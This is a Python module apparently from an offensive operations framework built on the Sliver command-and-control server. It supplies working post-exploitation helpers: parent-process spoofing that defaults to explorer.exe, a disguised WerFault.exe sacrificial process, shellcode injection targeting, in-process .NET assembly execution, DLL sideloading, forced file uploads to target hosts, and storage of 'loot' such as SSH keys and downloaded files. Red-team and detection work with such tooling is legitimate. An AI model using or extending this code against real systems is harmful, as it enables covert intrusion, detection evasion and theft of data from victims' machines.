"""Base operation utilities shared by all operation modules."""

import gzip
import logging
from pathlib import Path

from ..core import sliver_client, task_manager
from ..core.async_bridge import submit_async
from ..core.database import get_db, execute_write
from ..core.config import LOOT_DIR

logger = logging.getLogger(__name__)

# Default sacrificial process settings
DEFAULT_PROCESS = r"C:\Windows\System32\WerFault.exe"
DEFAULT_PROCESS_ARGS = ["-u", "-p", "1234", "-s", "65536"]
DEFAULT_PPID_NAME = "explorer.exe"


class BaseOperation:
    """Mixin providing common operation utilities."""

    def __init__(self, op_id: str, session_id: str, target_type: str = "session", action_id: str = None):
        self.op_id = op_id
        self.session_id = session_id
        self.target_type = target_type
        self.action_id = action_id

    def log(self, message: str, level: str = "info"):
        task_manager.log_operation(self.op_id, message, level, action_id=self.action_id)

    def log_cmd(self, cmd_type: str, exe: str, args: list = None, dest: str = None):
        """Log a Sliver command in console-style format.

        Examples:
            op.log_cmd("execute", "cmd.exe", ["/c", "set"])
            op.log_cmd("upload", "winpeas.exe", dest="C:\\Windows\\Temp\\wp.exe")
            op.log_cmd("rm", "C:\\Windows\\Temp\\wp.exe")
            op.log_cmd("download", "C:\\Users\\user\\.ssh\\authorized_keys")
        """
        if cmd_type == "upload" and dest:
            self.log(f"[*] {cmd_type} -- {exe} -> {dest}")
        elif args:
            parts = " ".join(str(a) for a in args)
            self.log(f"[*] {cmd_type} -- {exe} {parts}")
        else:
            self.log(f"[*] {cmd_type} -- {exe}")

    async def get_session(self):
        """Get interactive session (backward compat)."""
        return await sliver_client.interact_session(self.session_id)

    async def get_interact(self):
        """Get interactive session or beacon depending on target_type."""
        if self.target_type == "beacon":
            return await sliver_client.interact_beacon(self.session_id)
        return await sliver_client.interact_session(self.session_id)

    def _resolve_hostname(self) -> str:
        """Look up hostname for the current session/beacon ID.

        Uses the Sliver session cache (populated by dashboard polling) as the
        primary source, since the local DB sessions table may not have hostname.
        """
        hostname = sliver_client.get_hostname_for_session(self.session_id)
        if hostname:
            return hostname
        # Fallback to local DB
        try:
            db = get_db()
            for table in ("sessions", "beacons"):
                row = db.execute(
                    f"SELECT hostname FROM {table} WHERE id = ?", (self.session_id,)
                ).fetchone()
                if row and row["hostname"]:
                    return row["hostname"]
        except Exception:
            pass
        return ""

    def store_loot(
        self,
        loot_type: str,
        name: str,
        content: str = None,
        file_path: str = None,
        remote_path: str = None,
        description: str = None,
        size_bytes: int = None,
    ):
        hostname = self._resolve_hostname()
        execute_write(
            """INSERT INTO loot (operation_id, session_id, action_id, loot_type, name,
               description, file_path, content, remote_path, size_bytes, hostname)
               VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)""",
            (
                self.op_id,
                self.session_id,
                self.action_id,
                loot_type,
                name,
                description,
                file_path,
                content,
                remote_path,
                size_bytes,
                hostname,
            ),
        )

        # Also push to Sliver server loot store (fire-and-forget)
        try:
            data = None
            if file_path and Path(file_path).exists():
                data = Path(file_path).read_bytes()
            elif content:
                data = content.encode("utf-8")
            if data:
                loot_name = f"{name} [{self.session_id[:8]}]"
                submit_async(sliver_client.server_loot_add(loot_name, data))
        except Exception:
            pass  # Best-effort, don't fail the operation


async def resolve_ppid(session, ppid_value: str) -> int:
    """Resolve a PPID value to an integer PID.

    Accepts either a numeric PID string or a process name (e.g. "explorer.exe").
    If a name is given, uses ps() to find the first matching process.
    Returns 0 if resolution fails (Sliver treats 0 as "don't spoof").
    """
    if not ppid_value:
        return 0
    ppid_value = ppid_value.strip()
    # If it's already a number, use it directly
    try:
        return int(ppid_value)
    except ValueError:
        pass
    # It's a process name — resolve via ps()
    try:
        processes = await session.ps()
        for proc in processes:
            if hasattr(proc, "Executable") and proc.Executable.lower() == ppid_value.lower():
                return proc.Pid
    except Exception as e:
        logger.warning(f"ps() failed during PPID resolution: {e}")
    return 0


def parse_process_params(params: dict) -> dict:
    """Extract process spoofing parameters from action params.

    Returns a dict with:
        process: str — sacrificial process path
        process_args: list[str] — arguments for the sacrificial process
        ppid: str — parent PID (numeric or process name, resolved later)
    """
    process = params.get("process", "").strip() or DEFAULT_PROCESS
    ppid = params.get("ppid", "").strip() or DEFAULT_PPID_NAME

    raw_args = params.get("process_args", "").strip()
    if raw_args:
        process_args = raw_args.split()
    else:
        process_args = list(DEFAULT_PROCESS_ARGS)

    return {"process": process, "process_args": process_args, "ppid": ppid}


def parse_execute_params(params: dict) -> dict:
    """Extract execution parameters for the 'execute' method (ppid only).

    Uses the dedicated execute_ppid field if set, otherwise falls
    back to the general ppid field for backward compatibility.

    Returns a dict with:
        ppid: str — parent PID (numeric or process name, resolved later)
    """
    ppid = params.get("execute_ppid", "").strip()
    if not ppid:
        ppid = params.get("ppid", "").strip() or DEFAULT_PPID_NAME
    return {"ppid": ppid}


def parse_shellcode_params(params: dict) -> dict:
    """Extract shellcode injection parameters.

    Returns a dict with:
        shellcode_pid: str — target process name or PID for injection.
                             Empty string means pid 0 (inject into self).
    """
    return {"shellcode_pid": params.get("shellcode_pid", "").strip()}


async def resolve_shellcode_pid(session, pid_value: str) -> int:
    """Resolve a shellcode injection target to an integer PID.

    Accepts either a numeric PID string or a process name (e.g. "notepad.exe").
    If a name is given, uses ps() to find the first matching process.
    Returns 0 if empty or resolution fails (pid 0 = inject into current process).
    """
    if not pid_value:
        return 0
    pid_value = pid_value.strip()
    if not pid_value:
        return 0
    try:
        return int(pid_value)
    except ValueError:
        pass
    try:
        processes = await session.ps()
        for proc in processes:
            if hasattr(proc, "Executable") and proc.Executable.lower() == pid_value.lower():
                return proc.Pid
    except Exception as e:
        logger.warning(f"ps() failed during shellcode PID resolution: {e}")
    return 0


async def upload_overwrite(session, remote_path: str, data: bytes, timeout: int = 300):
    """Upload a file to the target with Overwrite=true.

    sliver-py 0.0.19's UploadReq proto doesn't include the Overwrite field
    (added in newer Sliver servers as field 7).  We build the request normally,
    serialize it, then append the Overwrite field as raw protobuf bytes so the
    server accepts the upload even when the file already exists.
    """
    from sliver.pb.sliverpb import sliver_pb2

    req = sliver_pb2.UploadReq(Path=remote_path, Data=data, IsIOC=False)
    req.Request.SessionID = session._session.ID
    req.Request.Timeout = int(timeout * 1_000_000_000)

    # Append Overwrite=true (field 7, wire type 0/varint, value 1)
    # Tag byte: (7 << 3) | 0 = 0x38, value: 0x01
    raw_request = req.SerializeToString() + b"\x38\x01"

    call = session._channel.unary_unary(
        "/rpcpb.SliverRPC/Upload",
        request_serializer=lambda x: x,
        response_deserializer=sliver_pb2.Upload.FromString,
    )
    return await call(raw_request, timeout=timeout)


async def execute_long(
    session, exe: str, args: list[str] = None, output: bool = True,
    timeout: int = 300, ppid: int = 0,
):
    """Execute a command with a custom timeout and optional PPID spoofing.

    sliver-py's session.execute() hardcodes timeout=self.timeout and
    doesn't expose PPid.  This builds the request manually.
    """
    from sliver.pb.sliverpb import sliver_pb2

    req = sliver_pb2.ExecuteReq(Path=exe, Args=args or [], Output=output)
    if ppid:
        req.PPid = ppid
    req.Request.SessionID = session._session.ID
    req.Request.Timeout = int(timeout * 1_000_000_000)
    return await session._stub.Execute(req, timeout=timeout)


def _encode_varint(value: int) -> bytes:
    """Encode an integer as a protobuf varint."""
    result = b""
    while value > 0x7F:
        result += bytes([0x80 | (value & 0x7F)])
        value >>= 7
    result += bytes([value])
    return result


async def execute_assembly_inprocess(
    session,
    assembly: bytes,
    arguments: str | list[str] = "",
    timeout: int = 600,
    process: str = "",
    ppid: int = 0,
    process_args: list[str] = None,
):
    """Execute a .NET assembly in-process with a long timeout.

    sliver-py's execute_assembly() doesn't expose InProcess or per-call
    timeout, so we build the protobuf request and call the gRPC stub directly.

    Arguments can be a string (split on whitespace) or a list of strings
    (each element becomes one Main(string[] args) entry).

    Note: Sliver's server converts Request.Timeout via Go's time.Duration()
    which uses nanoseconds.  We must pass seconds * 1e9 so the server
    doesn't fall back to its 30-second minimum.

    Note: sliver-py has Arguments as scalar string (field 2) but the server
    expects repeated string.  We serialize the request without Arguments,
    then manually append each arg as a separate field-2 entry so the
    implant receives them as individual Main(string[] args) elements.
    """
    from sliver.pb.sliverpb import sliver_pb2

    req = sliver_pb2.ExecuteAssemblyReq()
    req.Assembly = assembly
    # Don't set req.Arguments — we'll encode it as repeated below
    req.Process = process or DEFAULT_PROCESS
    req.IsDLL = False
    req.Arch = "x84"
    req.ClassName = ""
    req.Method = ""
    req.AppDomain = ""
    req.InProcess = True
    if ppid:
        req.PPid = ppid
    req.Request.SessionID = session._session.ID
    req.Request.Timeout = int(timeout * 1_000_000_000)

    # Build argument list: accept str (split on whitespace) or list[str]
    if isinstance(arguments, list):
        arg_list = arguments
    else:
        arg_list = arguments.split() if arguments else []

    # Serialize base request, then append Arguments as repeated string
    # field 2 entries (tag 0x12 = field 2, wire type 2)
    base_bytes = req.SerializeToString()
    args_bytes = b""
    for arg in arg_list:
        encoded = arg.encode("utf-8")
        args_bytes += b"\x12" + _encode_varint(len(encoded)) + encoded

    # Append ProcessArgs as repeated string field 11 entries
    # Tag: (11 << 3) | 2 = 0x5a, wire type 2 (length-delimited)
    pa_bytes = b""
    for pa in (process_args or []):
        encoded = pa.encode("utf-8")
        pa_bytes += b"\x5a" + _encode_varint(len(encoded)) + encoded

    raw_request = base_bytes + args_bytes + pa_bytes

    # Call gRPC directly with raw bytes to bypass sliver-py's scalar
    # serializer which would discard the repeated string encoding
    call = session._channel.unary_unary(
        "/rpcpb.SliverRPC/ExecuteAssembly",
        request_serializer=lambda x: x,
        response_deserializer=sliver_pb2.ExecuteAssembly.FromString,
    )
    return await call(raw_request, timeout=timeout)


async def execute_assembly_sacrificial(
    session,
    assembly: bytes,
    arguments: str = "",
    timeout: int = 600,
    process: str = "",
    ppid: int = 0,
    process_args: list[str] = None,
):
    """Execute a .NET assembly in a sacrificial process with a long timeout.

    Uses the standard (non-in-process) execute-assembly path.  sliver-py's
    execute_assembly() doesn't expose per-call timeout so we build the
    protobuf request and call the gRPC stub directly.

    For the sacrificial-process path, Donut joins all arguments with spaces
    and bakes them into the shellcode, so sending Arguments as a scalar
    string (sliver-py's encoding) is fine.
    """
    from sliver.pb.sliverpb import sliver_pb2

    req = sliver_pb2.ExecuteAssemblyReq()
    req.Assembly = assembly
    req.Arguments = arguments  # scalar string — Donut joins anyway
    req.Process = process or DEFAULT_PROCESS
    req.IsDLL = False
    req.Arch = "x84"
    req.ClassName = ""
    req.Method = ""
    req.AppDomain = ""
    req.InProcess = False
    if ppid:
        req.PPid = ppid
    req.Request.SessionID = session._session.ID
    req.Request.Timeout = int(timeout * 1_000_000_000)

    # Append ProcessArgs as repeated string field 11 entries
    # since sliver-py 0.0.19 doesn't expose this field natively.
    # Tag: (11 << 3) | 2 = 0x5a, wire type 2 (length-delimited)
    base_bytes = req.SerializeToString()
    pa_bytes = b""
    for pa in (process_args or []):
        encoded = pa.encode("utf-8")
        pa_bytes += b"\x5a" + _encode_varint(len(encoded)) + encoded

    if pa_bytes:
        raw_request = base_bytes + pa_bytes
        call = session._channel.unary_unary(
            "/rpcpb.SliverRPC/ExecuteAssembly",
            request_serializer=lambda x: x,
            response_deserializer=sliver_pb2.ExecuteAssembly.FromString,
        )
        return await call(raw_request, timeout=timeout)

    call = session._channel.unary_unary(
        "/rpcpb.SliverRPC/ExecuteAssembly",
        request_serializer=sliver_pb2.ExecuteAssemblyReq.SerializeToString,
        response_deserializer=sliver_pb2.ExecuteAssembly.FromString,
    )
    return await call(req, timeout=timeout)


async def sideload_with_params(
    session,
    data: bytes,
    process_name: str = "",
    arguments: str = "",
    entry_point: str = "",
    kill: bool = False,
    ppid: int = 0,
    process_args: list[str] = None,
    timeout: int = 60,
):
    """Sideload a shared library with PPid and ProcessArgs support.

    sliver-py 0.0.19's sideload() doesn't pass PPid or ProcessArgs fields.
    We build the SideloadReq manually and append the missing fields as raw
    protobuf bytes, similar to how upload_overwrite handles the Overwrite field.
    """
    from sliver.pb.sliverpb import sliver_pb2

    req = sliver_pb2.SideloadReq(
        Data=data,
        ProcessName=process_name or DEFAULT_PROCESS,
        Args=arguments,
        EntryPoint=entry_point,
        Kill=kill,
    )
    req.Request.SessionID = session._session.ID
    req.Request.Timeout = int(timeout * 1_000_000_000)

    base_bytes = req.SerializeToString()
    extra = b""

    # Append PPid (field 10, wire type 0/varint)
    # Tag: (10 << 3) | 0 = 0x50
    if ppid:
        extra += b"\x50" + _encode_varint(ppid)

    # Append ProcessArgs as repeated string (field 11, wire type 2)
    # Tag: (11 << 3) | 2 = 0x5a
    for pa in (process_args or []):
        encoded = pa.encode("utf-8")
        extra += b"\x5a" + _encode_varint(len(encoded)) + encoded

    raw_request = base_bytes + extra

    call = session._channel.unary_unary(
        "/rpcpb.SliverRPC/Sideload",
        request_serializer=lambda x: x,
        response_deserializer=sliver_pb2.Sideload.FromString,
    )
    return await call(raw_request, timeout=timeout)


def extract_download_data(dl) -> bytes:
    """Extract raw file bytes from a Sliver Download protobuf.

    Sliver compresses download data with gzip by default.
    The Encoder field indicates the compression method.
    """
    data = dl.Data
    if not data:
        return b""
    if getattr(dl, "Encoder", "") == "gzip":
        try:
            data = gzip.decompress(data)
        except (gzip.BadGzipFile, OSError):
            pass  # Not actually gzip, use raw data
    return data


def _normalize_text_encoding(data: bytes) -> bytes:
    """Detect UTF-16/BOM encoded text and convert to UTF-8.

    Windows files (e.g. PowerShell history) are often UTF-16LE with BOM,
    which renders as garbage if read as UTF-8.
    """
    # UTF-16 BOM (LE or BE) — use 'utf-16' which auto-detects and strips BOM
    if data[:2] in (b"\xff\xfe", b"\xfe\xff"):
        try:
            return data.decode("utf-16").encode("utf-8")
        except (UnicodeDecodeError, UnicodeEncodeError):
            pass
    # UTF-8 BOM
    if data[:3] == b"\xef\xbb\xbf":
        return data[3:]
    # Heuristic: lots of null bytes interspersed usually means UTF-16 without BOM
    if len(data) > 4 and (data[1::2] == b"\x00" * (len(data) // 2)):
        try:
            return data.decode("utf-16-le").encode("utf-8")
        except (UnicodeDecodeError, UnicodeEncodeError):
            pass
    return data


_TEXT_EXTENSIONS = {".txt", ".ps1", ".log", ".csv", ".xml", ".json", ".ini", ".cfg", ".conf"}


def save_loot_file(op_id: str, session_id: str, filename: str, data: bytes) -> str:
    """Save loot file to local filesystem, return path."""
    loot_dir = LOOT_DIR / session_id[:8] / op_id[:8]
    loot_dir.mkdir(parents=True, exist_ok=True)

    safe_name = "".join(c if c.isalnum() or c in ".-_" else "_" for c in filename)
    file_path = loot_dir / safe_name

    # Normalize encoding for text files so they render properly
    ext = Path(filename).suffix.lower()
    if ext in _TEXT_EXTENSIONS:
        data = _normalize_text_encoding(data)

    with open(file_path, "wb") as f:
        f.write(data)

    return str(file_path)
